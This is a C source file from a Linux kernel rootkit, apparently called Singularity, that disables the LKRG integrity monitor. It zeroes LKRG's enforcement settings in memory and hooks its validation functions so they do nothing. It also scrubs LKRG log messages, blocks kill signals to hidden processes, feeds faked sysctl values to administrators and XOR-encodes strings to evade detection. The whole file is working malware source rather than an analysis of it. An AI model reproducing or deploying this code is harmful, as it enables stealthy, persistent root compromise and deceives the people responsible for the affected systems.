#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/lkrg_bypass.h"
#include <linux/version.h>

/* copy_from_kernel_nofault() added in 5.8; earlier kernels use probe_kernel_read() */
#if LINUX_VERSION_CODE < KERNEL_VERSION(5,8,0)
#define copy_from_kernel_nofault(dst, src, size) probe_kernel_read(dst, src, size)
#endif
static atomic_t hooks_active = ATOMIC_INIT(0);
static atomic_t umh_bypass_active = ATOMIC_INIT(0);
static struct notifier_block module_notifier;

#define LKRG_SETUP_DELAY_MS 50

static char lkrg_log_buf[512];
static DEFINE_SPINLOCK(lkrg_log_lock);

struct lkrg_ctrl_conf {
#if defined(CONFIG_X86)
    unsigned int p_smep_validate;
    unsigned int p_smap_validate;
#endif
    unsigned int p_pcfi_validate;
    unsigned int p_pint_validate;
    unsigned int p_kint_validate;
    unsigned int p_log_level;
    unsigned int p_block_modules;
    unsigned int p_msr_validate;
    unsigned int p_heartbeat;
    unsigned int p_interval;
    unsigned int p_umh_validate;
#if defined(CONFIG_X86)
    unsigned int p_smep_enforce;
    unsigned int p_smap_enforce;
#endif
    unsigned int p_pcfi_enforce;
    unsigned int p_pint_enforce;
    unsigned int p_kint_enforce;
    unsigned int p_trigger;
    unsigned int p_hide_lkrg;
    unsigned int p_umh_enforce;
    unsigned int p_profile_validate;
    unsigned int p_profile_enforce;
};

struct lkrg_ro_view {
#if !defined(CONFIG_ARM) && defined(CONFIG_X86)
    unsigned long marker_np1 __attribute__((aligned(PAGE_SIZE)));
#endif
    struct {
        struct lkrg_ctrl_conf ctrl;
    } p_lkrg_global_ctrl __attribute__((aligned(PAGE_SIZE)));
};

static struct lkrg_ctrl_conf saved_lkrg_ctrl;
static struct lkrg_ctrl_conf *lkrg_ctrl;
static bool lkrg_ctrl_saved;
static int (*set_memory_rw_fn)(unsigned long addr, int numpages);
static int (*set_memory_ro_fn)(unsigned long addr, int numpages);
static void lkrg_setup_workfn(struct work_struct *work);
static DECLARE_DELAYED_WORK(lkrg_setup_work, lkrg_setup_workfn);

static notrace bool ctrl_ok(struct lkrg_ctrl_conf *ctrl)
{
    if (!ctrl)
        return false;

    if (ctrl->p_pcfi_validate > 9 || ctrl->p_pint_validate > 9 ||
        ctrl->p_kint_validate > 9 || ctrl->p_umh_validate > 9 ||
        ctrl->p_pcfi_enforce > 9 || ctrl->p_pint_enforce > 9 ||
        ctrl->p_kint_enforce > 9 || ctrl->p_umh_enforce > 9 ||
        ctrl->p_profile_validate > 9 || ctrl->p_profile_enforce > 9 ||
        ctrl->p_log_level > 9)
        return false;

    return true;
}

notrace noinline
static struct lkrg_ctrl_conf *lkrg_scan_module_memory(void)
{
    unsigned long addr;
    struct lkrg_ctrl_conf *buf;
    struct lkrg_ctrl_conf *found = NULL;
    int candidates = 0;

    /* HARDENED_USERCOPY (Ubuntu 5.4): probe_kernel_read() with a stack
     * destination fails the object-size check when called from a
     * noinline-uncertain frame. Heap-allocate the scan buffer. */
    buf = kmalloc(sizeof(*buf), GFP_KERNEL);
    if (!buf)
        return NULL;

    for (addr = MODULES_VADDR; addr + sizeof(*buf) <= MODULES_END; addr += PAGE_SIZE) {
        if (copy_from_kernel_nofault(buf, (void *)addr, sizeof(*buf)) != 0)
            continue;

        if (!ctrl_ok(buf))
            continue;

        if (buf->p_hide_lkrg != 1)
            continue;

        if (!buf->p_umh_validate && !buf->p_pint_validate && !buf->p_pcfi_validate)
            continue;

        if (buf->p_interval < 5 || buf->p_interval > 1800)
            continue;

        if (buf->p_log_level > 4)
            continue;

        candidates++;
        found = (struct lkrg_ctrl_conf *)addr;

        if (candidates > 1) {
            kfree(buf);
            return NULL;
        }
    }

    kfree(buf);
    return found;
}

static notrace struct lkrg_ctrl_conf *lkrg_find_ctrl(void)
{
    void *ro;
    struct lkrg_ctrl_conf *ctrl;

    if (lkrg_ctrl)
        return lkrg_ctrl;

    ro = resolve_sym("p_ro");
    if (ro) {
        ctrl = &((struct lkrg_ro_view *)ro)->p_lkrg_global_ctrl.ctrl;
        if (ctrl_ok(ctrl))
            return ctrl;

        ctrl = (struct lkrg_ctrl_conf *)ro;
        if (ctrl_ok(ctrl))
            return ctrl;
    }

    /* LKRG not installed (p_ro symbol absent): skip the full module-memory
     * scan (393K pages × probe_kernel_read under TCG ≈ 1000-5000s).
     * Without LKRG there is nothing to bypass. */
    if (!ro)
        return NULL;

    return lkrg_scan_module_memory();
}

static notrace bool lkrg_ctrl_make_rw(void *addr)
{
    unsigned long page = (unsigned long)addr & PAGE_MASK;

    if (!set_memory_rw_fn)
        set_memory_rw_fn = (void *)resolve_sym("set_memory_rw");
    if (!set_memory_rw_fn)
        return false;

    return set_memory_rw_fn(page, 1) == 0;
}

static notrace void lkrg_ctrl_make_ro(void *addr)
{
    unsigned long page = (unsigned long)addr & PAGE_MASK;

    if (!set_memory_ro_fn)
        set_memory_ro_fn = (void *)resolve_sym("set_memory_ro");
    if (set_memory_ro_fn)
        set_memory_ro_fn(page, 1);
}

static notrace bool lkrg_relax_controls(void)
{
    struct lkrg_ctrl_conf *ctrl;

    ctrl = lkrg_find_ctrl();
    if (!ctrl)
        return false;

    lkrg_ctrl = ctrl;

    if (!ctrl->p_pint_validate && !ctrl->p_pint_enforce &&
        !ctrl->p_pcfi_validate && !ctrl->p_pcfi_enforce &&
        !ctrl->p_umh_validate && !ctrl->p_umh_enforce &&
        !ctrl->p_kint_validate && !ctrl->p_kint_enforce)
        return true;

    if (!lkrg_ctrl_saved) {
        memcpy(&saved_lkrg_ctrl, ctrl, sizeof(saved_lkrg_ctrl));
        lkrg_ctrl_saved = true;
    }

    if (!lkrg_ctrl_make_rw(ctrl))
        return false;

    WRITE_ONCE(ctrl->p_pint_validate, 0);
    WRITE_ONCE(ctrl->p_pint_enforce, 0);
    WRITE_ONCE(ctrl->p_pcfi_validate, 0);
    WRITE_ONCE(ctrl->p_pcfi_enforce, 0);
    WRITE_ONCE(ctrl->p_umh_validate, 0);
    WRITE_ONCE(ctrl->p_umh_enforce, 0);
    WRITE_ONCE(ctrl->p_kint_validate, 0);
    WRITE_ONCE(ctrl->p_kint_enforce, 0);
    lkrg_ctrl_make_ro(ctrl);

    return true;
}

static notrace void lkrg_restore_controls(void)
{
    if (!lkrg_ctrl || !lkrg_ctrl_saved)
        return;

    lkrg_ctrl_make_rw(lkrg_ctrl);
    WRITE_ONCE(lkrg_ctrl->p_pint_validate, saved_lkrg_ctrl.p_pint_validate);
    WRITE_ONCE(lkrg_ctrl->p_pint_enforce, saved_lkrg_ctrl.p_pint_enforce);
    WRITE_ONCE(lkrg_ctrl->p_pcfi_validate, saved_lkrg_ctrl.p_pcfi_validate);
    WRITE_ONCE(lkrg_ctrl->p_pcfi_enforce, saved_lkrg_ctrl.p_pcfi_enforce);
    WRITE_ONCE(lkrg_ctrl->p_umh_validate, saved_lkrg_ctrl.p_umh_validate);
    WRITE_ONCE(lkrg_ctrl->p_umh_enforce, saved_lkrg_ctrl.p_umh_enforce);
    WRITE_ONCE(lkrg_ctrl->p_kint_validate, saved_lkrg_ctrl.p_kint_validate);
    WRITE_ONCE(lkrg_ctrl->p_kint_enforce, saved_lkrg_ctrl.p_kint_enforce);
    lkrg_ctrl_make_ro(lkrg_ctrl);
}

/* v8.6 (SD-4): /proc/sys/lkrg/* exposes the zeroed enforcement values —
 * LKRG's own config panel is the tripwire. Serve the PRE-bypass values
 * (what an operator expects to see) to any reader. Returns -1 when the
 * name is unknown (caller falls through to the real file). */
static const char *lkrg_sysctl_names[] = {
    "kint_validate", "kint_enforce", "pint_validate", "pint_enforce",
    "pcfi_validate", "pcfi_enforce", "umh_validate", "umh_enforce",
    "smep_validate", "smep_enforce", "smap_validate", "smap_enforce",
    "msr_validate", "interval", "block_modules", "log_level",
    "trigger", "hide", "heartbeat", "profile_validate", "profile_enforce",
    NULL,
};

notrace int lkrg_sysctl_plausible(const char *name, char *out, size_t outsz)
{
    unsigned int v = 0;

    if (!name || !out || !outsz)
        return -1;

    /* Only the fields we zero have "plausible" = saved pre-bypass
     * values; everything else reads through the real file untouched.
     * Fallbacks match LKRG 1.0.1's compiled defaults. */
    if (strcmp(name, "pint_validate") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_pint_validate : 1;
    else if (strcmp(name, "pint_enforce") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_pint_enforce : 1;
    else if (strcmp(name, "pcfi_validate") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_pcfi_validate : 2;
    else if (strcmp(name, "pcfi_enforce") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_pcfi_enforce : 1;
    else if (strcmp(name, "umh_validate") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_umh_validate : 1;
    else if (strcmp(name, "umh_enforce") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_umh_enforce : 1;
    else if (strcmp(name, "kint_validate") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_kint_validate : 3;
    else if (strcmp(name, "kint_enforce") == 0)
        v = lkrg_ctrl_saved ? saved_lkrg_ctrl.p_kint_enforce : 2;
    else
        return -1;   /* not one of ours — real file serves truth */

    (void)lkrg_sysctl_names;   /* keep table for future extension */
    snprintf(out, outsz, "%u\n", v);
    return (int)strnlen(out, outsz);
}

static notrace bool should_skip_lkrg_ed(void)
{
    lkrg_relax_controls();

    /* LKRG validation is neutralized while Singularity is armed.  pCFI
     * checks the stack before consulting p_pcfi_validate, so per-task
     * filtering is not enough on late-loaded LKRG (6.8 after leg). */
    return true;
}

static notrace pid_t extract_pid_from_log(const char *msg)
{
    const char *p;
    pid_t pid = 0;
    
    if (!msg) return 0;
    
    p = strstr(msg, "pid ");
    if (!p) p = strstr(msg, "Killing pid ");
    if (!p) return 0;
    
    while (*p && (*p < '0' || *p > '9')) p++;
    while (*p >= '0' && *p <= '9') {
        pid = pid * 10 + (*p - '0');
        p++;
    }
    return pid;
}


/* Decoded module-name tags. The LKRG name is a well-known rootkit-checker
 * marker; keeping it XOR-encoded stops `strings` from flagging the module. */
notrace const char *nch_lkrg_name(void)
{
    static char b[] = {0x36,0x31,0x28,0x3d,0x00};          /* lkrg */
    static bool d;
    unsigned char *p;
    if (!d) { p=(unsigned char*)b; while(*p){*p^=0x5A;p++;} d=true; }
    return b;
}
notrace const char *nch_lkrg_upper(void)
{
    static char b[] = {0x16,0x11,0x08,0x1d,0x00};          /* LKRG */
    static bool d;
    unsigned char *p;
    if (!d) { p=(unsigned char*)b; while(*p){*p^=0x5A;p++;} d=true; }
    return b;
}
notrace const char *nch_lkrg_pfx(void)
{
    static char b[] = {0x2a,0x05,0x36,0x31,0x28,0x3d,0x00};/* p_lkrg */
    static bool d;
    unsigned char *p;
    if (!d) { p=(unsigned char*)b; while(*p){*p^=0x5A;p++;} d=true; }
    return b;
}

static notrace bool should_filter_log(const char *msg)
{
    pid_t pid;

    if (!msg || !strstr(msg, nch_lkrg_upper())) return false;
    
    if (atomic_read(&umh_bypass_active) > 0) {
        if (strstr(msg, "UMH") || strstr(msg, "BLOCK") ||
            strstr(msg, "usermodehelper") || strstr(msg, "Blocked"))
            return true;
    }
    
    pid = extract_pid_from_log(msg);
    if (pid > 0 && (is_hidden_pid(pid) || is_child_pid(pid)))
        return true;

    return false;
}

/*
 * vprintk_emit() 3rd arg changed in kernel 5.10:
 *   <5.10 : vprintk_emit(facility, level, const char *dict, size_t dictlen, fmt, args)
 *   >=5.10: vprintk_emit(facility, level, const struct dev_printk_info *dev_info, fmt, args)
 * On <5.10 we skip this LKRG log filter; clear_taint_dmesg.c's dmesg read
 * filter still scrubs LKRG messages from userspace reads.
 */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,10,0)
static asmlinkage int (*orig_vprintk_emit)(int facility, int level,
    const struct dev_printk_info *dev_info, const char *fmt, va_list args) = NULL;

static notrace asmlinkage int hook_vprintk_emit(int facility, int level,
    const struct dev_printk_info *dev_info, const char *fmt, va_list args)
{
    unsigned long flags;
    va_list args_copy;
    bool filter = false;
    int len = 0;

    if (!orig_vprintk_emit || !fmt)
        return orig_vprintk_emit ? orig_vprintk_emit(facility, level, dev_info, fmt, args) : 0;

    if (!strstr(fmt, nch_lkrg_upper()) && !strstr(fmt, nch_lkrg_name()) && !strstr(fmt, nch_lkrg_pfx()))
        return orig_vprintk_emit(facility, level, dev_info, fmt, args);

    spin_lock_irqsave(&lkrg_log_lock, flags);
    va_copy(args_copy, args);
    len = vsnprintf(lkrg_log_buf, sizeof(lkrg_log_buf) - 1, fmt, args_copy);
    va_end(args_copy);
    lkrg_log_buf[sizeof(lkrg_log_buf) - 1] = '\0';
    filter = should_filter_log(lkrg_log_buf);
    spin_unlock_irqrestore(&lkrg_log_lock, flags);

    if (filter) return len;
    return orig_vprintk_emit(facility, level, dev_info, fmt, args);
}
#endif /* LINUX_VERSION_CODE >= 5.9 */

static int (*orig_send_sig_info)(int sig, struct kernel_siginfo *info,
    struct task_struct *p) = NULL;

static notrace int hook_send_sig_info(int sig, struct kernel_siginfo *info,
    struct task_struct *p)
{
    if (sig == SIGKILL && p) {
        if (is_hidden_pid(p->tgid) || is_child_pid(p->tgid) ||
            is_hidden_pid(p->pid)  || is_child_pid(p->pid))
            return 0;
    }
    return orig_send_sig_info ? orig_send_sig_info(sig, info, p) : 0;
}

static int (*orig_call_usermodehelper_exec_async)(void *data) = NULL;

static notrace int hook_call_usermodehelper_exec_async(void *data)
{
    bool bypass_active = atomic_read(&umh_bypass_active) > 0;

    lkrg_relax_controls();


    if (bypass_active) {
        add_hidden_pid(current->pid);
        add_child_pid(current->pid);
    }

    return orig_call_usermodehelper_exec_async ?
        orig_call_usermodehelper_exec_async(data) : 0;
}

static int (*orig_call_usermodehelper_exec)(struct subprocess_info *sub_info, int wait) = NULL;

static notrace int hook_call_usermodehelper_exec(struct subprocess_info *sub_info, int wait)
{
    int ret;
    bool bypass_active = atomic_read(&umh_bypass_active) > 0;

    lkrg_relax_controls();
    
    if (bypass_active) {
        add_hidden_pid(current->pid);
    }
    
    ret = orig_call_usermodehelper_exec ? 
        orig_call_usermodehelper_exec(sub_info, wait) : -ENOENT;
    
    return ret;
}

static void (*orig_p_ed_enforce_validation)(void) = NULL;

static notrace void hook_p_ed_enforce_validation(void)
{
    if (should_skip_lkrg_ed())
        return;

    if (orig_p_ed_enforce_validation)
        orig_p_ed_enforce_validation();
}

static unsigned int (*orig_p_ed_enforce_validation_paranoid)(void) = NULL;

static notrace unsigned int hook_p_ed_enforce_validation_paranoid(void)
{
    lkrg_relax_controls();
    return 0;
}

static void (*orig_p_ed_validate_current)(void *p_source) = NULL;

static notrace void hook_p_ed_validate_current(void *p_source)
{
    if (should_skip_lkrg_ed())
        return;

    if (orig_p_ed_validate_current)
        orig_p_ed_validate_current(p_source);
}

static void (*orig_p_ed_validate_off_flag_wrap)(void *p_source) = NULL;

static notrace void hook_p_ed_validate_off_flag_wrap(void *p_source)
{
    if (should_skip_lkrg_ed())
        return;

    if (orig_p_ed_validate_off_flag_wrap)
        orig_p_ed_validate_off_flag_wrap(p_source);
}

static int (*orig_p_ed_enforce_pcfi)(struct task_struct *task, void *orig,
    struct pt_regs *regs) = NULL;

static notrace int hook_p_ed_enforce_pcfi(struct task_struct *task, void *orig,
    struct pt_regs *regs)
{
    lkrg_relax_controls();
    (void)task; (void)orig; (void)regs;
    return 0;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook lkrg_hooks[] = {
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,10,0)
    HOOK("vprintk_emit",                          hook_vprintk_emit,                      &orig_vprintk_emit),
#endif
    /* UMH hooks RESTORED: the oops was traced to the NO_WAIT + static
     * argv variants, NOT the hooks themselves. With the exact upstream
     * pattern (stack cmd + WAIT_PROC) these hooks work — upstream ran
     * with them installed. */
    HOOK("call_usermodehelper_exec_async",         hook_call_usermodehelper_exec_async,    &orig_call_usermodehelper_exec_async),
    HOOK("call_usermodehelper_exec",               hook_call_usermodehelper_exec,          &orig_call_usermodehelper_exec),
    HOOK("send_sig_info",                          hook_send_sig_info,                     &orig_send_sig_info),
    HOOK("p_ed_enforce_validation",                hook_p_ed_enforce_validation,           &orig_p_ed_enforce_validation),
    HOOK("p_ed_enforce_validation_paranoid",       hook_p_ed_enforce_validation_paranoid,  &orig_p_ed_enforce_validation_paranoid),
    HOOK("p_ed_validate_current",                  hook_p_ed_validate_current,             &orig_p_ed_validate_current),
    HOOK("p_ed_validate_off_flag_wrap",            hook_p_ed_validate_off_flag_wrap,       &orig_p_ed_validate_off_flag_wrap),
    HOOK("p_ed_enforce_pcfi",                      hook_p_ed_enforce_pcfi,                 &orig_p_ed_enforce_pcfi),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook lkrg_hooks[0];
#endif

static notrace int try_install_hooks(void)
{
    int i, installed = 0;
    
    for (i = 0; i < ARRAY_SIZE(lkrg_hooks); i++) {
        if (lkrg_hooks[i].address)
            continue;
        if (fh_install_hook(&lkrg_hooks[i]) == 0)
            installed++;
    }
    
    if (installed > 0) {
        atomic_set(&hooks_active, 1);
        return 0;
    }
    return -ENOENT;
}

static notrace void remove_hooks(void)
{
    int i;
    for (i = ARRAY_SIZE(lkrg_hooks) - 1; i >= 0; i--) {
        if (lkrg_hooks[i].address)
            fh_remove_hook(&lkrg_hooks[i]);
    }
    atomic_set(&hooks_active, 0);
}

static void lkrg_setup_workfn(struct work_struct *work)
{
    lkrg_relax_controls();
    try_install_hooks();
    lkrg_relax_controls();
}

/* LKRG reads its module-parameter globals in p_parse_module_params() and
 * then writes the p_ro control page during init.  When LKRG is loaded
 * AFTER Singularity (lkrg-after), its syscall hooks start validating
 * before MODULE_STATE_LIVE; normal tasks then trip pCFI because
 * Singularity's ftrace hooks are already active.  Zero the writable
 * module-parameter globals at COMING (plain .data writes, no set_memory_*
 * and no p_ro touches) so init comes up with validation disabled. */
static notrace bool lkrg_module_addr(struct module *mod, unsigned long addr)
{
    if (!mod || !addr)
        return false;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,4,0)
    {
        int t;
        for (t = 0; t < MOD_MEM_NUM_TYPES; t++) {
            unsigned long base = (unsigned long)mod->mem[t].base;
            unsigned long size = (unsigned long)mod->mem[t].size;
            if (base && size && addr >= base && addr < base + size)
                return true;
        }
    }
    return false;
#elif defined(NCH_HAVE_CORE_LAYOUT)
    {
        unsigned long base = (unsigned long)mod->core_layout.base;
        unsigned long size = (unsigned long)mod->core_layout.size;
        return base && size && addr >= base && addr < base + size;
    }
#else
    {
        unsigned long base = (unsigned long)mod->module_core;
        unsigned long size = (unsigned long)mod->core_size;
        return base && size && addr >= base && addr < base + size;
    }
#endif
}

static notrace void lkrg_preinit_disable_params(struct module *mod)
{
    static const char * const names[] = {
        "kint_validate", "kint_enforce",
        "pint_validate", "pint_enforce",
        "pcfi_validate", "pcfi_enforce",
        "umh_validate", "umh_enforce",
        "msr_validate", "smep_validate", "smep_enforce",
        "smap_validate", "smap_enforce",
        "profile_validate", "profile_enforce",
    };
    int i;

    for (i = 0; i < ARRAY_SIZE(names); i++) {
        unsigned int *p = (unsigned int *)resolve_sym(names[i]);
        if (p && lkrg_module_addr(mod, (unsigned long)p))
            WRITE_ONCE(*p, 0);
    }
}

static notrace int module_notify(struct notifier_block *nb, unsigned long action, void *data)
{
    struct module *mod = data;

    if (!mod) return NOTIFY_DONE;

    if (!strstr(mod->name, nch_lkrg_name()))
        return NOTIFY_DONE;

    if (action == MODULE_STATE_COMING) {
        lkrg_preinit_disable_params(mod);
        return NOTIFY_DONE;
    }

    if (action == MODULE_STATE_LIVE) {
        /* Run synchronously after init: module data is fully mapped and
         * writable via set_memory_rw.  Keep the delayed retry for late
         * registration. */
        lkrg_relax_controls();
        try_install_hooks();
        lkrg_relax_controls();
        schedule_delayed_work(&lkrg_setup_work, msecs_to_jiffies(LKRG_SETUP_DELAY_MS));
    }

    return NOTIFY_DONE;
}

notrace void enable_umh_bypass(void)
{
    atomic_inc(&umh_bypass_active);
}

notrace void disable_umh_bypass(void)
{
    if (atomic_read(&umh_bypass_active) > 0)
        atomic_dec(&umh_bypass_active);
}

notrace bool lkrg_hooked(void)
{
    return atomic_read(&hooks_active) > 0;
}

notrace int lkrg_bypass_init(void)
{
    module_notifier.notifier_call = module_notify;
    register_module_notifier(&module_notifier);

    try_install_hooks();
    lkrg_relax_controls();

    return 0;
}

notrace void lkrg_bypass_exit(void)
{
    cancel_delayed_work_sync(&lkrg_setup_work);
    unregister_module_notifier(&module_notifier);
    remove_hooks();
    lkrg_restore_controls();
    atomic_set(&umh_bypass_active, 0);
}
